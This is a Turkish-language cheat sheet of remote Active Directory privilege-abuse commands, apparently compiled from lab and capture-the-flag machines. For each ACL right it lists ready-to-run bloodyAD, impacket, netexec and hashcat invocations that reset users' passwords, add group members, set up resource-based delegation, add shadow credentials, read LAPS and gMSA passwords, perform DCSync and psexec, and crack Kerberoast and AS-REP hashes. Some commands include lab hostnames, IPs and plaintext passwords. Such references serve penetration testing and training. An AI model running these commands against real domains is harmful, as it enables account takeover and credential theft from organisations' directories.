# Active Directory ACL / Yetki İstismarı Cheat Sheet (Uzaktan)

## GenericAll (Kullanıcı Üzerinde)
```bash
python3 bloodyAD.py -u USER -p PASS -d DOMAIN --host DC set password TARGETUSER 'NewPass123!'
python3 bloodyAD.py -u USER -p PASS -d DOMAIN --host DC add genericAll TARGETUSER USER
net rpc password "TARGETUSER" "NewPass123!" -U "DOMAIN"/"USER"%"PASS" -S DC

rpcclient $> setuserinfo2 Administrator 24 'NewPassword123!'

KRB5CCNAME=gmsa01.ccache \
bloodyAD -d vintage.htb -H dc01.vintage.htb \
  -k \
  set password 'svc_sql' 'Password123!'
```

## GenericAll (Grup Üzerinde)
```bash
python3 bloodyAD.py -u USER -p PASS -d DOMAIN --host DC add groupMember 'TARGET GROUP' USER
```

## GenericAll (Bilgisayar Üzerinde)
```bash
python3 bloodyAD.py -u USER -p PASS -d DOMAIN --host DC set object TARGETCOMPUTER$ -a msDS-AllowedToActOnBehalfOfOtherIdentity -v SDDL
impacket-rbcd -delegate-to 'TARGETCOMPUTER$' -delegate-from 'ATTACKERCOMPUTER$' -action write DOMAIN/USER:PASS
impacket-getST -spn cifs/TARGETCOMPUTER.domain.local -impersonate Administrator DOMAIN/ATTACKERCOMPUTER\$:PASS
```

## GenericAll (GPO Üzerinde)
```bash
pyGPOAbuse.py -u USER -p PASS -d DOMAIN -k TARGETUSER --gpo-id GPO-GUID
```

## GenericWrite (Kullanıcı Üzerinde)
```bash
bloodyAD -d delegate.vl -H DC1.delegate.vl --dc-ip 10.129.40.34 \
  -u 'A.Briggs' -p 'P4ssw0rd1#123' \
  set object N.Thompson servicePrincipalName -v 'http/anything'
impacket-GetUserSPNs DOMAIN/USER:PASS -dc-ip DC -request-user TARGETUSER

python3 bloodyAD.py -u USER -p PASS -d DOMAIN --host DC add shadowCredentials TARGET
```

## GenericWrite (Grup Üzerinde)
```bash
python3 bloodyAD.py -u USER -p PASS -d DOMAIN --host DC add groupMember 'TARGET GROUP' USER
```

## GenericWrite (Bilgisayar Üzerinde)
```bash
python3 bloodyAD.py -u USER -p PASS -d DOMAIN --host DC add computer FAKECOMPUTER 'Passw0rd!'
```

## WriteOwner
```bash
python3 bloodyAD.py -u USER -p PASS -d DOMAIN --host DC set owner TARGETOBJECT USER
impacket-owneredit -action write -new-owner USER -target TARGETOBJECT DOMAIN/USER:PASS
```

## WriteDACL
```bash
impacket-dacledit -action write -rights FullControl -principal USER -target TARGETOBJECT DOMAIN/USER:PASS
python3 bloodyAD.py -u USER -p PASS -d DOMAIN --host DC add genericAll TARGETOBJECT USER
```

## Silinmiş Kullanıcıları Geri Yükleme
```powershell
"powershell.exe -NoProfile -ExecutionPolicy Bypass -Command Restore-ADObject 'CN=Todd Wolfe\0ADEL:1c6b1deb-c372-4cbb-87b1-15031de169db,CN=Deleted Objects,DC=voleur,DC=htb'"

$pass = ConvertTo-SecureString 'M1XyC9pW7qT5Vn' -AsPlainText -Force
$cred = New-Object System.Management.Automation.PSCredential('voleur.htb\svc_ldap', $pass)
Restore-ADObject -Identity 'CN=Todd Wolfe\0ADEL:1c6b1deb-c372-4cbb-87b1-15031de169db,CN=Deleted Objects,DC=voleur,DC=htb' -Credential $cred

Get-ADUser -Identity "todd.wolfe" -Properties *
```

## WriteProperty / Self (Üyelik) — AddSelf
```bash
python3 bloodyAD.py -u USER -p PASS -d DOMAIN --host DC add groupMember 'TARGET GROUP' USER
```

## AddMember
```bash
bloodyAD -u 'IT-Computer3$' -p 'Rusty88!' -d rustykey.htb --host dc.rustykey.htb --dc-ip 10.129.232.127 -k add groupMember 'helpdesk' 'IT-Computer3$'

export KRB5CCNAME=/home/sako/Labaratory/GMSA01.ccache
bloodyAD -d vintage.htb -H dc01.vintage.htb \        
  -k \
  add groupMember 'SERVICEMANAGERS' 'GMSA01$'

net rpc group addmem "TARGET GROUP" "USER" -U DOMAIN/USER%PASS -S DC
```

## ForceChangePassword
```bash
python3 bloodyAD.py -u USER -p PASS -d DOMAIN --host DC set password TARGETUSER 'NewPass123!'
impacket-changepasswd DOMAIN/TARGETUSER@DC -newpass 'NewPass123!' -altuser DOMAIN/USER -altpass PASS
rpcclient $> setuserinfo2 <target_username> 23 'YeniSifre123!'
```

## AllExtendedRights (Kullanıcı Üzerinde)
```bash
python3 bloodyAD.py -u USER -p PASS -d DOMAIN --host DC set password TARGETUSER 'NewPass123!'
```

## AllExtendedRights (Grup Üzerinde)
```bash
python3 bloodyAD.py -u USER -p PASS -d DOMAIN --host DC add groupMember 'TARGET GROUP' USER
```

## DCSync
```bash
impacket-secretsdump -just-dc DOMAIN/USER:PASS@DC
python3 bloodyAD.py -u USER -p PASS -d DOMAIN --host DC get object DC-DN --attr ntSecurityDescriptor
```

## Owns (Nesne Sahibi)
```bash
impacket-owneredit -action write -new-owner USER -target TARGETOBJECT DOMAIN/USER:PASS
impacket-dacledit -action write -rights FullControl -principal USER -target TARGETOBJECT DOMAIN/USER:PASS
```

## WriteSPN (Targeted Kerberoasting)
```bash
python3 bloodyAD.py -u USER -p PASS -d DOMAIN --host DC set object TARGETUSER -a servicePrincipalName -v 'fake/spn'
nxc ldap 10.129.27.30 -u emily -p UXLCI5iETUsIBoFVTj8yQFKoHjXmb --kerberoasting hashes.txt
hashcat -m 13100 hashes.txt rockyou.txt
```

## AddKeyCredentialLink (Shadow Credentials)
```bash
impacket-getTGT voleur.htb/svc_ldap:'M1XyC9pW7qT5Vn' -dc-ip 10.129.232.130
export KRB5CCNAME=svc_ldap.ccache

python3 /home/sako/Tools/pywhisker.py -d "voleur.htb" -u "svc_ldap" -k --no-pass \
  --target "lacey.miller" --action "add" \
  --dc-ip 10.129.232.130 --dc-host dc.voleur.htb

python3 /home/sako/Special-Tools/Active-Directory/PKINITtools/gettgtpkinit.py -cert-pfx emf0FNob.pfx \                          
  -pfx-pass 1QWwRKK7F8PBhYhXUhsp -dc-ip 10.129.232.130 \
  voleur.htb/lacey.miller lacey_miller.ccache

```

## WriteAccountRestrictions (RBCD Kurulumu)
```bash
python3 bloodyAD.py -u USER -p PASS -d DOMAIN --host DC add computer ATTACKERCOMPUTER 'Passw0rd!'
impacket-rbcd -delegate-to 'TARGETCOMPUTER$' -delegate-from 'ATTACKERCOMPUTER$' -action write DOMAIN/USER:PASS
```

## ReadLAPSPassword
```bash
python3 bloodyAD.py -u USER -p PASS -d DOMAIN --host DC get search --filter '(objectClass=computer)' --attr ms-Mcs-AdmPwd
netexec ldap DC -u USER -p PASS -M laps
gMSADumper.py -u USER -p PASS -d DOMAIN
```

## ReadGMSAPassword
```bash
export KRB5CCNAME=/path/to/ticket.ccache \
bloodyAD -d vintage.htb -H dc01.vintage.htb \
  --kerberos \
  get object 'gmsa01$' \
  --attr msDS-ManagedPassword

nxc ldap 10.10.10.10 -u user -p password --gmsa
```

## Devre Dışı Hesabı Etkinleştirme
```bash
KRB5CCNAME=gmsa01.ccache \
bloodyAD -d vintage.htb -H dc01.vintage.htb \
  -k \
  set object 'svc_sql' userAccountControl \
  -v 512
```


## AdminTo / Yerel Yönetici
```bash
impacket-psexec DOMAIN/USER:PASS@TARGETCOMPUTER
impacket-wmiexec DOMAIN/USER:PASS@TARGETCOMPUTER
impacket-secretsdump DOMAIN/USER:PASS@TARGETCOMPUTER
```

## Kerberoasting (SPN Hesapları)
```bash
impacket-GetUserSPNs DOMAIN/USER:PASS -dc-ip DC -request -outputfile hashes.txt
hashcat -m 13100 hashes.txt rockyou.txt
```

## AS-REP Roasting (Ön Kimlik Doğrulamasız)
```bash
impacket-GetNPUsers DOMAIN/ -usersfile users.txt -dc-ip DC -no-pass -format hashcat
hashcat -m 18200 hashes.txt rockyou.txt
```

## PasswordNotRequired
```bash
netexec ldap DC -u USER -p PASS -M user-desc
crackmapexec ldap DC -u USER -p '' --shares
```
